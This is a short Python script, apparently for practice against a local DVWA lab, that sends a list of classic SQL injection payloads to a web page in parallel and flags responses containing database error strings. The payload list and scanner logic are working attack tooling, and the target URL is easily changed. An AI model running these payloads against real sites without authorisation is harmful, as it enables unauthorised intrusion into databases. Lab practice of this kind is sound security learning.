import requests
import time
from concurrent.futures import ThreadPoolExecutor

# 🔗 Target URL (change this to your DVWA/local URL)
url = "http://localhost/dvwa/vulnerabilities/sqli/?id=1"
# 💉 SQL Injection Payloads
payloads = [
    "' OR '1'='1",
    "' OR 1=1--",
    "' UNION SELECT NULL--",
    "' AND 1=2--",
    "' OR 'a'='a",
    "' OR 1=1#",
    "' OR '1'='1' --"
]

# 🔍 Error patterns (for detection)
error_signatures = [
    "sql syntax",
    "mysql",
    "warning",
    "unterminated",
    "odbc",
    "error in your sql"
]

# 📝 Logging function
def log_result(data):
    with open("results.txt", "a") as file:
        file.write(data + "\n")

# 🔍 Vulnerability check
def is_vulnerable(response):
    for error in error_signatures:
        if error in response.text.lower():
            return True
    return False

# 🚀 Test each payload
def test_payload(payload):
    test_url = url + payload

    try:
        response = requests.get(test_url, timeout=5)

        if is_vulnerable(response):
            result = f"[VULNERABLE] {test_url}"
            print(result)
            log_result(result)
        else:
            result = f"[SAFE] {test_url}"
            print(result)

        # ⏳ Rate limiting (avoid overload)
        time.sleep(1)

    except requests.exceptions.RequestException:
        print(f"[ERROR] Failed request: {test_url}")

# 🧠 Main scanner
def run_scanner():
    print("🔍 Starting SQL Injection Scanner...\n")

    # ⚡ Concurrency (multi-threading)
    with ThreadPoolExecutor(max_workers=5) as executor:
        executor.map(test_payload, payloads)

    print("\n✅ Scan Completed! Check results.txt")

# ▶️ Run
if __name__ == "__main__":
    run_scanner()